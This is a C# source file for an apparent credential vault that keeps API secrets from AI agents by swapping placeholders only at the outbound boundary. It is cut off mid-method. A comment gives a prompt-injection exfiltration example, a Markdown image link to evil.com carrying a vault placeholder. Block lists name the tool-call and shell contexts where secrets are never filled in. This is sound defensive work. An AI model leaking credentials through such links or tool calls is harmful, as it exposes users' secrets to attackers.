// SPDX-License-Identifier: GPL-3.0-or-later
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;

namespace LockTier.Presentation;

public sealed record VaultSecretMetadata(
    string Alias,
    string Placeholder,
    string MaskedPreview,
    string? AllowedHost,
    DateTimeOffset UpdatedUtc);

/// <summary>
/// Layer 11: Cross-platform (Windows, Linux, macOS, CLI) Agent Secret Vault &amp; Zero-Knowledge Proxy store.
/// Stores sensitive API credentials encrypted at rest (AES-256-GCM with per-file random 256-bit key
/// locked to the current user via 0600 Unix permissions or user-profile AppData directory).
/// AI agents only ever hold opaque placeholders (<c>lt_vault_&lt;alias&gt;</c>); <see cref="LockTierGatewayEngine"/>
/// swaps placeholders for real secrets strictly at the outbound HTTPS boundary (optionally pinned to
/// <c>AllowedHost</c>) and scrubs any accidental echo-back on the inbound response.
/// </summary>
public sealed class AgentSecretVault
{
    public const string PlaceholderPrefix = "lt_vault_";
    private const int NonceSize = 12;
    private const int TagSize = 16;
    private const int KeySize = 32;
    private static readonly byte[] DpapiMagicPrefix = Encoding.ASCII.GetBytes("LTV2DPAPI");
    private static readonly byte[] DpapiEntropy = Encoding.UTF8.GetBytes("LockTier.AgentSecretVault.v2");
    private const string KeychainMarkerPrefix = "LTV2:KEYCHAIN:";
    private const string LibsecretMarkerPrefix = "LTV2:LIBSECRET:";
    private const string OsKeystoreService = "locktier.agent-vault";

    private static readonly string[] LinuxSecretToolCandidates =
    [
        "/usr/bin/secret-tool",
        "/bin/secret-tool",
        "/usr/local/bin/secret-tool",
    ];

    private static string? ResolveLinuxSecretTool()
    {
        foreach (var candidate in LinuxSecretToolCandidates)
        {
            if (File.Exists(candidate))
            {
                return candidate;
            }
        }

        return null;
    }

    private static readonly TimeSpan RegexTimeout = TimeSpan.FromMilliseconds(200);
    private static readonly Regex AliasRegex = new(
        @"^[a-z0-9][a-z0-9_-]{1,47}$",
        RegexOptions.Compiled,
        RegexTimeout);

    private static readonly Regex PlaceholderRegex = new(
        @"\blt_vault_([a-z0-9][a-z0-9_-]{1,47})\b",
        RegexOptions.Compiled | RegexOptions.IgnoreCase,
        RegexTimeout);

    // K150 (Rehydration Boundary): Detect placeholders embedded inside URLs or Markdown links/images
    // so prompt injection cannot exfiltrate real secrets via ![x](https://evil.com/?k=lt_vault_alias).
    private static readonly Regex UnsafeUrlOrMarkdownPlaceholderRegex = new(
        @"(?:(?:(?:[a-z][a-z0-9+.-]*:)?//|(?:[a-z][a-z0-9+.-]*):[\\/]{1,2})[^\s""'<>)\]]*|!?\[[^\]]*\]\([^)]*)\blt_vault_[a-z0-9][a-z0-9_-]{1,47}\b[^\s""'<>)\]]*",
        RegexOptions.Compiled | RegexOptions.IgnoreCase,
        RegexTimeout);

    private static readonly HashSet<string> BlockedRehydrationJsonKeys = new(StringComparer.OrdinalIgnoreCase)
    {
        "tool_use", "tool_calls", "function_call", "function", "arguments",
        "command", "cmd", "bash", "shell", "script", "url", "uri", "href", "endpoint",
        "functionCall", "functionResponse", "toolUse", "toolResult",
    };

    private static readonly HashSet<string> BlockedRehydrationNodeTypes = new(StringComparer.OrdinalIgnoreCase)
    {
        "tool_use", "server_tool_use", "mcp_tool_use", "function_call", "tool_call",
        "tool_result", "mcp_tool_result", "function_call_output", "computer_call_output",
        "local_shell_call_output",
        // Standard OpenAI Responses API tool-call / tool-output node types (K150 completeness).
        "custom_tool_call", "custom_tool_call_output", "apply_patch_call", "apply_patch_call_output",
        "local_shell_call", "computer_call", "code_interpreter_call", "image_generation_call",
        "mcp_list_tools", "mcp_approval_request", "mcp_approval_response",
    };

    private readonly string _vaultDir;
    private readonly string _keyPath;
    private readonly string _dataPath;
    private readonly object _sync = new();

    private static readonly HashSet<string> BlockedRehydrationServerToolNodeTypes = new(StringComparer.OrdinalIgnoreCase)
    {
        "web_search_tool_result", "mcp_call", "code_execution_tool_result",
        "bash_code_execution_tool_result", "text_editor_code_execution_tool_result",
    };

    public AgentSecretVault(string? vaultDirectory = null)
    {
        _vaultDir = string.IsNullOrWhiteSpace(vaultDirectory)
            ? GetDefaultVaultDirectory()
            : Path.GetFullPath(vaultDirectory);
        _keyPath = Path.Combine(_vaultDir, "vault.key");
        _dataPath = Path.Combine(_vaultDir, "secrets.v1.enc");
    }

    public string VaultDirectory => _vaultDir;

    public static string GetDefaultVaultDirectory()
    {
        if (OperatingSystem.IsWindows())
        {
            var localApp = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            return Path.Combine(localApp, "LockTier", "vault");
        }

        var xdg = Environment.GetEnvironmentVariable("XDG_CONFIG_HOME");
        if (!string.IsNullOrWhiteSpace(xdg))
        {
            return Path.Combine(xdg, "locktier", "vault");
        }

        var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        return Path.Combine(home, ".config", "locktier", "vault");
    }

    public static string NormalizeAlias(string alias)
    {
        if (string.IsNullOrWhiteSpace(alias))
        {
            throw new ArgumentException("Vault alias cannot be empty.", nameof(alias));
        }

        var normalized = alias.Trim().ToLowerInvariant();
        if (normalized.StartsWith(PlaceholderPrefix, StringComparison.Ordinal))
        {
            normalized = normalized[PlaceholderPrefix.Length..];
        }

        if (!AliasRegex.IsMatch(normalized))
        {
            throw new ArgumentException(
                "Vault alias must be 2-48 chars of lowercase letters, digits, '-' or '_'.",
                nameof(alias));
        }

        return normalized;
    }

    public static string FormatPlaceholder(string alias) => PlaceholderPrefix + NormalizeAlias(alias);

    public static string MaskSecret(string secret)
    {
        if (string.IsNullOrEmpty(secret) || secret.Length < 8)
        {
            return "****";
        }

        return "****" + secret[^4..];
    }

    public VaultSecretMetadata SetSecret(string alias, string secretValue, string? allowedHost = null)
    {
        var normalized = NormalizeAlias(alias);
        if (string.IsNullOrWhiteSpace(secretValue))
        {
            throw new ArgumentException("Secret value cannot be empty.", nameof(secretValue));
        }

        var cleanHost = string.IsNullOrWhiteSpace(allowedHost)
            ? null
            : allowedHost.Trim().ToLowerInvariant();

        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            var now = DateTimeOffset.UtcNow;
            entries[normalized] = new StoredVaultEntry
            {
                Alias = normalized,
                Secret = secretValue,
                AllowedHost = cleanHost,
                UpdatedUtc = now,
            };
            SaveEntriesUnlocked(entries);

            return new VaultSecretMetadata(
                normalized,
                PlaceholderPrefix + normalized,
                MaskSecret(secretValue),
                cleanHost,
                now);
        }
    }

    public bool DeleteSecret(string alias)
    {
        var normalized = NormalizeAlias(alias);
        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            if (!entries.Remove(normalized))
            {
                return false;
            }

            SaveEntriesUnlocked(entries);
            return true;
        }
    }

    public IReadOnlyList<VaultSecretMetadata> ListSecrets()
    {
        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            return entries.Values
                .OrderBy(e => e.Alias, StringComparer.Ordinal)
                .Select(e => new VaultSecretMetadata(
                    e.Alias,
                    PlaceholderPrefix + e.Alias,
                    MaskSecret(e.Secret),
                    e.AllowedHost,
                    e.UpdatedUtc))
                .ToList();
        }
    }

    public bool TryGetSecretForHost(string alias, string? upstreamHost, out string secretValue)
    {
        secretValue = string.Empty;
        if (string.IsNullOrWhiteSpace(alias))
        {
            return false;
        }

        string normalized;
        try
        {
            normalized = NormalizeAlias(alias);
        }
        catch
        {
            return false;
        }

        lock (_sync)
        {
            var entries = LoadEntriesUnlocked();
            if (!entries.TryGetValue(normalized, out var entry) || string.IsNullOrEmpty(entry.Secret))
            {
                return false;
            }

            if (!IsHostAllowed(entry.AllowedHost, upstreamHost))
            {
                return false;
            }

            secretValue = entry.Secret;
            return true;
        }
    }

    /// <summary>
    /// Substitutes <c>lt_vault_&lt;alias&gt;</c> placeholders in <paramref name="input"/> for secrets
    /// authorized for <paramref name="upstreamHost"/>. Records every injected secret into
    /// <paramref name="injectedSecrets"/> so the caller can scrub accidental echo-backs on inbound responses.
    /// </summary>
    public string SubstitutePlaceholders(
        string input,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        out int substitutedCount) =>
        SubstitutePlaceholders(input, upstreamHost, injectedSecrets, out substitutedCount, enforceSafeBodyContext: false, out _);

    /// <summary>
    /// K150 (Rehydration Boundary): When <paramref name="enforceSafeBodyContext"/> is true, refuses to
    /// rehydrate <c>lt_vault_&lt;alias&gt;</c> placeholders inside JSON <c>tool_use</c>/<c>tool_calls</c>/
    /// <c>function_call</c>/<c>arguments</c>/<c>command</c>/<c>url</c> contexts, raw HTTP(S) URLs, or
    /// Markdown link/image targets so prompt injection cannot exfiltrate raw secrets through tools or URLs.
    /// </summary>
    public string SubstitutePlaceholders(
        string input,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        out int substitutedCount,
        bool enforceSafeBodyContext,
        out int blockedContextCount)
    {
        substitutedCount = 0;
        blockedContextCount = 0;
        if (string.IsNullOrEmpty(input) || !input.Contains(PlaceholderPrefix, StringComparison.OrdinalIgnoreCase))
        {
            return input;
        }

        if (!enforceSafeBodyContext)
        {
            return SubstituteRawText(input, upstreamHost, injectedSecrets, allowUnsafeContexts: true, out substitutedCount, out blockedContextCount);
        }

        var trimmed = input.TrimStart().TrimStart('\uFEFF');
        if (trimmed.StartsWith('{') || trimmed.StartsWith('['))
        {
            try
            {
                var rootNode = System.Text.Json.Nodes.JsonNode.Parse(input);
                if (rootNode is not null)
                {
                    var localSub = 0;
                    var localBlocked = 0;
                    WalkJsonNodeForSafeSubstitution(rootNode, upstreamHost, injectedSecrets, inBlockedContext: false, ref localSub, ref localBlocked);
                    substitutedCount = localSub;
                    blockedContextCount = localBlocked;
                    return localSub > 0 ? rootNode.ToJsonString() : input;
                }
            }
            catch
            {
                // Fail closed below: ambiguous/malformed JSON (duplicate keys, trailing commas,
                // comments, BOM prefixes) cannot be classified safely.
            }

            // K150 fail-closed: never fall back to raw substitution for JSON-looking bodies,
            // because blocked keys such as tool_use/arguments/command would be rehydrated.
            blockedContextCount = PlaceholderRegex.Count(input);
            return input;
        }

        return SubstituteRawText(input, upstreamHost, injectedSecrets, allowUnsafeContexts: false, out substitutedCount, out blockedContextCount);
    }

    private void WalkJsonNodeForSafeSubstitution(
        System.Text.Json.Nodes.JsonNode? node,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        bool inBlockedContext,
        ref int substitutedCount,
        ref int blockedContextCount)
    {
        if (node is System.Text.Json.Nodes.JsonObject obj)
        {
            var isToolObject = inBlockedContext;
            if (!isToolObject &&
                obj.TryGetPropertyValue("role", out var roleNode) &&
                roleNode is System.Text.Json.Nodes.JsonValue roleValue &&
                roleValue.TryGetValue<string>(out var roleStr) &&
                (string.Equals(roleStr, "tool", StringComparison.OrdinalIgnoreCase) ||
                 string.Equals(roleStr, "function", StringComparison.OrdinalIgnoreCase)))
            {
                // OpenAI Chat Completions / legacy function tool-output messages carry their
                // role at the message level with no type:"tool_result" wrapper object.
                isToolObject = true;
            }

            if (!isToolObject &&
                obj.TryGetPropertyValue("type", out var typeNode) &&
                typeNode is System.Text.Json.Nodes.JsonValue tv &&
                tv.TryGetValue<string>(out var typeStr) &&
                (BlockedRehydrationNodeTypes.Contains(typeStr) ||
                 BlockedRehydrationServerToolNodeTypes.Contains(typeStr)))
            {
                isToolObject = true;
            }

            foreach (var key in obj.Select(kv => kv.Key).ToList())
            {
                var child = obj[key];
                var childBlocked = isToolObject || BlockedRehydrationJsonKeys.Contains(key);
                if (child is System.Text.Json.Nodes.JsonValue val && val.TryGetValue<string>(out var str))
                {
                    if (!str.Contains(PlaceholderPrefix, StringComparison.OrdinalIgnoreCase))
                    {
                        continue;
                    }

                    if (childBlocked)
                    {
                        blockedContextCount += PlaceholderRegex.Count(str);
                        continue;
                    }

                    var replaced = SubstituteRawText(str, upstreamHost, injectedSecrets, allowUnsafeContexts: false, out var sub, out var blk);
                    substitutedCount += sub;
                    blockedContextCount += blk;
                    if (sub > 0)
                    {
                        obj[key] = replaced;
                    }
                }
                else
                {
                    WalkJsonNodeForSafeSubstitution(child, upstreamHost, injectedSecrets, childBlocked, ref substitutedCount, ref blockedContextCount);
                }
            }
        }
        else if (node is System.Text.Json.Nodes.JsonArray arr)
        {
            for (var i = 0; i < arr.Count; i++)
            {
                var item = arr[i];
                if (item is System.Text.Json.Nodes.JsonValue val && val.TryGetValue<string>(out var str))
                {
                    if (!str.Contains(PlaceholderPrefix, StringComparison.OrdinalIgnoreCase))
                    {
                        continue;
                    }

                    if (inBlockedContext)
                    {
                        blockedContextCount += PlaceholderRegex.Count(str);
                        continue;
                    }

                    var replaced = SubstituteRawText(str, upstreamHost, injectedSecrets, allowUnsafeContexts: false, out var sub, out var blk);
                    substitutedCount += sub;
                    blockedContextCount += blk;
                    if (sub > 0)
                    {
                        arr[i] = replaced;
                    }
                }
                else
                {
                    WalkJsonNodeForSafeSubstitution(item, upstreamHost, injectedSecrets, inBlockedContext, ref substitutedCount, ref blockedContextCount);
                }
            }
        }
    }

    private string SubstituteRawText(
        string input,
        string? upstreamHost,
        ICollection<string>? injectedSecrets,
        bool allowUnsafeContexts,
        out int substitutedCount,
        out int blockedContextCount)
    {
        var unsafeSpans = allowUnsafeContexts
            ? null
            : UnsafeUrlOrMarkdownPlaceholderRegex.Matches(input)
                .Select(m => (Start: m.Index, End: m.Index + m.Length))
                .ToList();

        var localCount = 0;
        var localBlocked = 0;
        var result = PlaceholderRegex.Replace(input, m =>
        {
            if (unsafeSpans is not null && unsafeSpans.Any(s => m.Index >= s.Start && m.Index < s.End))
            {
                localBlocked++;
                return m.Value;
            }

            var alias = m.Groups[1].Value.ToLowerInvariant();
            if (TryGetSecretForHost(alias, upstreamHost, out var secret))
            {
                localCount++;
                injectedSecrets?.Add(secret);
                return secret;
            }

            // Leave placeholder untouched if alias does not exist or upstream host is not allowed.
            return m.Value;
        });

        substitutedCount = localCount;
        blockedContextCount = localBlocked;
        return result;
    }

    /// <summary>
    /// Scrubs any vault-injected secret values from an inbound response so an upstream echo or
    /// reflection attack can never expose the real credential back to the AI agent.
    /// </summary>
    public static string ScrubInjectedSecrets(string responseText, IEnumerable<string> injectedSecrets)
    {
        if (string.IsNullOrEmpty(responseText))
        {
            return responseText;
        }

        var secrets = injectedSecrets
            .Where(s => !string.IsNullOrEmpty(s))
            .Distinct(StringComparer.Ordinal)
            .ToList();
        if (secrets.Count == 0)
        {
            return responseText;
        }

        const string marker = "[LOCKTIER-VAULT-SCRUBBED]";
        // The replacement marker must never itself contain an injected secret, otherwise
        // scrubbing would re-introduce that secret into the output (e.g. secret "LOCKTIER").
        var replacement = secrets.Any(s => marker.Contains(s, StringComparison.Ordinal))
            ? string.Empty
            : marker;

        var scrubbed = responseText;
        foreach (var secret in secrets)
        {
            if (scrubbed.Contains(secret, StringComparison.Ordinal))
            {
                scrubbed = scrubbed.Replace(secret, replacement, StringComparison.Ordinal);
            }
        }

        // Replacing/deleting occurrences can join neighboring characters into a new occurrence
        // (and the marker-substring fallback is empty); repeat removal until none remain.
        while (true)
        {
            var remaining = secrets.FirstOrDefault(s => scrubbed.Contains(s, StringComparison.Ordinal));
            if (remaining is null)
            {
                break;
            }

            scrubbed = scrubbed.Replace(remaining, string.Empty, StringComparison.Ordinal);
        }

        return scrubbed;
    }

    public static bool IsHostAllowed(string? allowedHostPattern, string? upstreamHost)
    {
        if (string.IsNullOrWhiteSpace(allowedHostPattern))
        {
            return true;
        }

        if (string.IsNullOrWhiteSpace(upstreamHost))
        {
            return false;
        }

        var pattern = allowedHostPattern.Trim().ToLowerInvariant();
        var host = upstreamHost.Trim().ToLowerInvariant();
        if (pattern.StartsWith("*.", StringComparison.Ordinal))
        {
            var suffix = pattern[1..]; // ".openai.azure.com"
            return host.EndsWith(suffix, StringComparison.Ordinal) && host.Length > suffix.Length;
        }

        return string.Equals(host, pattern, StringComparison.Ordinal);
    }

    private Dictionary<string, StoredVaultEntry> LoadEntriesUnlocked()
    {
        if (!File.Exists(_dataPath) || !File.Exists(_keyPath))
        {
            return new Dictionary<string, StoredVaultEntry>(StringComparer.Ordinal);
        }

        var key = ReadMasterKeyUnlocked();
        try
        {
            var blob = File.ReadAllBytes(_dataPath);
            if (blob.Length < NonceSize + TagSize + 2)
            {
                return new Dictionary<string, StoredVaultEntry>(StringComparer.Ordinal);
            }

            var nonce = blob.AsSpan(0, NonceSize);
            var tag = blob.AsSpan(NonceSize, TagSize);
            var ciphertext = blob.AsSpan(NonceSize + TagSize);
            var plaintext = new byte[ciphertext.Length];

            using var aes = new AesGcm(key, TagSize);
            aes.Decrypt(nonce, ciphertext, tag, plaintext);

            var json = Encoding.UTF8.GetString(plaintext);
            CryptographicOperations.ZeroMemory(plaintext);

            var list = JsonSerializer.Deserialize<List<StoredVaultEntry>>(json) ?? new List<StoredVaultEntry>();
            var dict = new Dictionary<string, StoredVaultEntry>(StringComparer.Ordinal);
            foreach (var item in list)
            {
                if (!string.IsNullOrWhiteSpace(item.Alias))
                {
                    dict[item.Alias.ToLowerInvariant()] = item;
                }
            }

            return dict;
        }
        finally
        {
            CryptographicOperations.ZeroMemory(key);
        }
    }

    private void SaveEntriesUnlocked(Dictionary<string, StoredVaultEntry> entries)
    {
        EnsureVaultDirectoryUnlocked();
        var key = EnsureMasterKeyUnlocked();
        try
        {
            var json = JsonSerializer.Serialize(entries.Values.OrderBy(e => e.Alias, StringComparer.Ordinal).ToList());
            var plaintext = Encoding.UTF8.GetBytes(json);
            var nonce = RandomNumberGenerator.GetBytes(NonceSize);
            var ciphertext = new byte[plaintext.Length];
            var tag = new byte[TagSize];

            using var aes = new AesGcm(key, TagSize);
            aes.Encrypt(nonce, plaintext, ciphertext, tag);
            CryptographicOperations.ZeroMemory(plaintext);

            var blob = new byte[NonceSize + TagSize + ciphertext.Length];
            Buffer.BlockCopy(nonce, 0, blob, 0, NonceSize);
            Buffer.BlockCopy(tag, 0, blob, NonceSize, TagSize);
            Buffer.BlockCopy(ciphertext, 0, blob, NonceSize + TagSize, ciphertext.Length);

            var tmp = _dataPath + ".tmp";
            File.WriteAllBytes(tmp, blob);
            SetRestrictedPermissions(tmp);
            File.Move(tmp, _dataPath, overwrite: true);
            SetRestrictedPermissions(_dataPath);
        }
        finally
        {
            CryptographicOperations.ZeroMemory(key);
        }
    }

    private void EnsureVaultDirectoryUnlocked()
    {
        if (!Directory.Exists(_vaultDir))
        {
            Directory.CreateDirectory(_vaultDir);
        }

        if (!OperatingSystem.IsWindows())
        {
            try
            {
                File.SetUnixFileMode(
                    _vaultDir,
                    UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
            }
            catch
            {
                // Best-effort Unix mode
            }
        }
    }

    private byte[] EnsureMasterKeyUnlocked()
    {
        if (File.Exists(_keyPath))
        {
            return ReadMasterKeyUnlocked();
        }

        EnsureVaultDirectoryUnlocked();
        var key = RandomNumberGenerator.GetBytes(KeySize);
        PersistMasterKeyUnlocked(key);
        return key;
    }

    private byte[] ReadMasterKeyUnlocked()
    {
        var raw = File.ReadAllBytes(_keyPath);

        if (raw.Length > DpapiMagicPrefix.Length &&
            raw.AsSpan(0, DpapiMagicPrefix.Length).SequenceEqual(DpapiMagicPrefix))
        {
            if (!OperatingSystem.IsWindows())
            {
                throw new PlatformNotSupportedException("DPAPI-protected vault master key can only be decrypted on Windows.");
            }

            var unwrapped = UnprotectWindowsDpapi(raw.AsSpan(DpapiMagicPrefix.Length).ToArray());
            if (unwrapped.Length != KeySize)
            {
                CryptographicOperations.ZeroMemory(unwrapped);
                throw new InvalidDataException("Vault master key file is corrupted.");
            }

            return unwrapped;
        }

        var markerText = Encoding.UTF8.GetString(raw).Trim();
        if (markerText.StartsWith(KeychainMarkerPrefix, StringComparison.Ordinal))
        {
            var account = markerText[KeychainMarkerPrefix.Length..];
            var fromKeychain = TryReadMacOsKeychain(account)
                ?? throw new InvalidDataException("Vault master key could not be retrieved from macOS Keychain.");
            return fromKeychain;
        }

        if (markerText.StartsWith(LibsecretMarkerPrefix, StringComparison.Ordinal))
        {
            var account = markerText[LibsecretMarkerPrefix.Length..];
            var fromSecret = TryReadLinuxLibsecret(account)
                ?? throw new InvalidDataException("Vault master key could not be retrieved from Linux secret service.");
            return fromSecret;
        }

        // Legacy 32-byte plaintext vault.key: migrate transparently to OS-protected storage.
        if (raw.Length != KeySize)
        {
            throw new InvalidDataException("Vault master key file is corrupted.");
        }

        try
        {
            PersistMasterKeyUnlocked(raw);
        }
        catch
        {
            // Keep working even if migration fails on a read-only or headless environment.
        }

        return raw;
    }

    private void PersistMasterKeyUnlocked(byte[] key)
    {
        byte[] diskBytes;

        if (OperatingSystem.IsWindows())
        {
            var wrapped = ProtectWindowsDpapi(key);
            diskBytes = new byte[DpapiMagicPrefix.Length + wrapped.Length];
            Buffer.BlockCopy(DpapiMagicPrefix, 0, diskBytes, 0, DpapiMagicPrefix.Length);
            Buffer.BlockCopy(wrapped, 0, diskBytes, DpapiMagicPrefix.Length, wrapped.Length);
        }
        else if (OperatingSystem.IsMacOS() && TryStoreMacOsKeychain(GetVaultAccountId(), key))
        {
            diskBytes = Encoding.UTF8.GetBytes(KeychainMarkerPrefix + GetVaultAccountId());
        }
        else if (OperatingSystem.IsLinux() && TryStoreLinuxLibsecret(GetVaultAccountId(), key))
        {
            diskBytes = Encoding.UTF8.GetBytes(LibsecretMarkerPrefix + GetVaultAccountId());
        }
        else
        {
            // Headless Unix fallback without an active OS keyring: 0600 file in user config dir.
            diskBytes = key;
        }

        var tmp = _keyPath + ".tmp";
        File.WriteAllBytes(tmp, diskBytes);
        SetRestrictedPermissions(tmp);
        File.Move(tmp, _keyPath, overwrite: true);
        SetRestrictedPermissions(_keyPath);
    }

    private string GetVaultAccountId()
    {
        var hash = SHA256.HashData(Encoding.UTF8.GetBytes(_vaultDir));
        return Convert.ToHexString(hash).ToLowerInvariant()[..24];
    }

    private static byte[] ProtectWindowsDpapi(byte[] plaintext)
    {
        const int CryptProtectUiForbidden = 0x1;
        var inBlob = default(DataBlob);
        var entropyBlob = default(DataBlob);
        var outBlob = default(DataBlob);

        try
        {
            inBlob = CreateBlob(plaintext);
            entropyBlob = CreateBlob(DpapiEntropy);
            if (!CryptProtectData(
                    ref inBlob,
                    "LockTier Agent Secret Vault",
                    ref entropyBlob,
                    IntPtr.Zero,
                    IntPtr.Zero,
                    CryptProtectUiForbidden,
                    out outBlob))
            {
                throw new CryptographicException(Marshal.GetLastWin32Error());
            }

            var protectedBytes = new byte[outBlob.CbData];
            Marshal.Copy(outBlob.PbData, protectedBytes, 0, outBlob.CbData);
            return protectedBytes;
        }
        finally
        {
            FreeInputBlob(ref inBlob);
            FreeInputBlob(ref entropyBlob);
            if (outBlob.PbData != IntPtr.Zero)
            {
                LocalFree(outBlob.PbData);
            }
        }
    }

    private static byte[] UnprotectWindowsDpapi(byte[] protectedBytes)
    {
        const int CryptProtectUiForbidden = 0x1;
        var inBlob = default(DataBlob);
        var entropyBlob = default(DataBlob);
        var outBlob = default(DataBlob);

        try
        {
            inBlob = CreateBlob(protectedBytes);
            entropyBlob = CreateBlob(DpapiEntropy);
            if (!CryptUnprotectData(
                    ref inBlob,
                    IntPtr.Zero,
                    ref entropyBlob,
                    IntPtr.Zero,
                    IntPtr.Zero,
                    CryptProtectUiForbidden,
                    out outBlob))
            {
                throw new CryptographicException(Marshal.GetLastWin32Error());
            }

            var plaintext = new byte[outBlob.CbData];
            Marshal.Copy(outBlob.PbData, plaintext, 0, outBlob.CbData);
            return plaintext;
        }
        finally
        {
            FreeInputBlob(ref inBlob);
            FreeInputBlob(ref entropyBlob);
            if (outBlob.PbData != IntPtr.Zero)
            {
                LocalFree(outBlob.PbData);
            }
        }
    }

    private static DataBlob CreateBlob(byte[] data)
    {
        var ptr = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, ptr, data.Length);
        return new DataBlob { CbData = data.Length, PbData = ptr };
    }

    private static void FreeInputBlob(ref DataBlob blob)
    {
        if (blob.PbData != IntPtr.Zero)
        {
            var zeros = new byte[blob.CbData];
            Marshal.Copy(zeros, 0, blob.PbData, blob.CbData);
            Marshal.FreeHGlobal(blob.PbData);
            blob.PbData = IntPtr.Zero;
            blob.CbData = 0;
        }
    }

    private static bool TryStoreMacOsKeychain(string account, byte[] key)
    {
        try
        {
            var b64 = Convert.ToBase64String(key);
            using var proc = new Process();
            proc.StartInfo = new ProcessStartInfo("/usr/bin/security")
            {
                UseShellExecute = false,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                CreateNoWindow = true,
            };
            proc.StartInfo.ArgumentList.Add("add-generic-password");
            proc.StartInfo.ArgumentList.Add("-U");
            proc.StartInfo.ArgumentList.Add("-s");
            proc.StartInfo.ArgumentList.Add(OsKeystoreService);
            proc.StartInfo.ArgumentList.Add("-a");
            proc.StartInfo.ArgumentList.Add(account);
            proc.StartInfo.ArgumentList.Add("-w");
            proc.StartInfo.ArgumentList.Add(b64);
            proc.Start();
            return proc.WaitForExit(3000) && proc.ExitCode == 0;
        }
        catch
        {
            return false;
        }
    }

    private static byte[]? TryReadMacOsKeychain(string account)
    {
        try
        {
            using var proc = new Process();
            proc.StartInfo = new ProcessStartInfo("/usr/bin/security")
            {
                UseShellExecute = false,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                CreateNoWindow = true,
            };
            proc.StartInfo.ArgumentList.Add("find-generic-password");
            proc.StartInfo.ArgumentList.Add("-s");
            proc.StartInfo.ArgumentList.Add(OsKeystoreService);
            proc.StartInfo.ArgumentList.Add("-a");
            proc.StartInfo.ArgumentList.Add(account);
            proc.StartInfo.ArgumentList.Add("-w");
            proc.Start();
            var stdout = proc.StandardOutput.ReadToEndAsync();
            var stderr = proc.StandardError.ReadToEndAsync();
            if (!proc.WaitForExit(3000))
            {
                try
                {
                    if (!proc.HasExited)
                    {
                        proc.Kill(entireProcessTree: true);
                    }
                }
                catch (Exception exception) when (exception is InvalidOperationException or System.ComponentModel.Win32Exception)
                {
                }

                return null;
            }

            var output = stdout.GetAwaiter().GetResult().Trim();
            _ = stderr.GetAwaiter().GetResult();
            if (proc.ExitCode != 0 || string.IsNullOrEmpty(output))
            {
                return null;
            }

            var bytes = Convert.FromBase64String(output);
            return bytes.Length == KeySize ? bytes : null;
        }
        catch
        {
            return null;
        }
    }

    private static bool TryStoreLinuxLibsecret(string account, byte[] key)
    {
        try
        {
            var secretTool = ResolveLinuxSecretTool();
            if (secretTool is null)
            {
                return false;
            }

            var b64 = Convert.ToBase64String(key);
            using var proc = new Process();
            proc.StartInfo = new ProcessStartInfo(secretTool)
            {
                UseShellExecute = false,
                RedirectStandardInput = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                CreateNoWindow = true,
            };
            proc.StartInfo.ArgumentList.Add("store");
            proc.StartInfo.ArgumentList.Add("--label=LockTier Agent Secret Vault");
            proc.StartInfo.ArgumentList.Add("service");
            proc.StartInfo.ArgumentList.Add(OsKeystoreService);
            proc.StartInfo.ArgumentList.Add("account");
            proc.StartInfo.ArgumentList.Add(account);
            proc.Start();
            proc.StandardInput.Write(b64);
            proc.StandardInput.Close();
            return proc.WaitForExit(3000) && proc.ExitCode == 0;
        }
        catch
        {
            return false;
        }
    }

    private static byte[]? TryReadLinuxLibsecret(string account)
    {
        try
        {
            var secretTool = ResolveLinuxSecretTool();
            if (secretTool is null)
            {
                return null;
            }

            using var proc = new Process();
            proc.StartInfo = new ProcessStartInfo(secretTool)
            {
                UseShellExecute = false,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                CreateNoWindow = true,
            };
            proc.StartInfo.ArgumentList.Add("lookup");
            proc.StartInfo.ArgumentList.Add("service");
            proc.StartInfo.ArgumentList.Add(OsKeystoreService);
            proc.StartInfo.ArgumentList.Add("account");
            proc.StartInfo.ArgumentList.Add(account);
            proc.Start();
            var stdout = proc.StandardOutput.ReadToEndAsync();
            var stderr = proc.StandardError.ReadToEndAsync();
            if (!proc.WaitForExit(3000))
            {
                try
                {
                    if (!proc.HasExited)
                    {
                        proc.Kill(entireProcessTree: true);
                    }
                }
                catch (Exception exception) when (exception is InvalidOperationException or System.ComponentModel.Win32Exception)
                {
                }

                return null;
            }

            var output = stdout.GetAwaiter().GetResult().Trim();
            _ = stderr.GetAwaiter().GetResult();
            if (proc.ExitCode != 0 || string.IsNullOrEmpty(output))
            {
                return null;
            }

            var bytes = Convert.FromBase64String(output);
            return bytes.Length == KeySize ? bytes : null;
        }
        catch
        {
            return null;
        }
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct DataBlob
    {
        public int CbData;
        public IntPtr PbData;
    }

    [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    [DefaultDllImportSearchPaths(DllImportSearchPath.System32)]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool CryptProtectData(
        ref DataBlob pDataIn,
        string? szDataDescr,
        ref DataBlob pOptionalEntropy,
        IntPtr pvReserved,
        IntPtr pPromptStruct,
        int dwFlags,
        out DataBlob pDataOut);

    [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    [DefaultDllImportSearchPaths(DllImportSearchPath.System32)]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool CryptUnprotectData(
        ref DataBlob pDataIn,
        IntPtr ppszDataDescr,
        ref DataBlob pOptionalEntropy,
        IntPtr pvReserved,
        IntPtr pPromptStruct,
        int dwFlags,
        out DataBlob pDataOut);

    [DllImport("kernel32.dll", SetLastError = true)]
    [DefaultDllImportSearchPaths(DllImportSearchPath.System32)]
    private static extern IntPtr LocalFree(IntPtr hMem);

    private static void SetRestrictedPermissions(string path)
    {
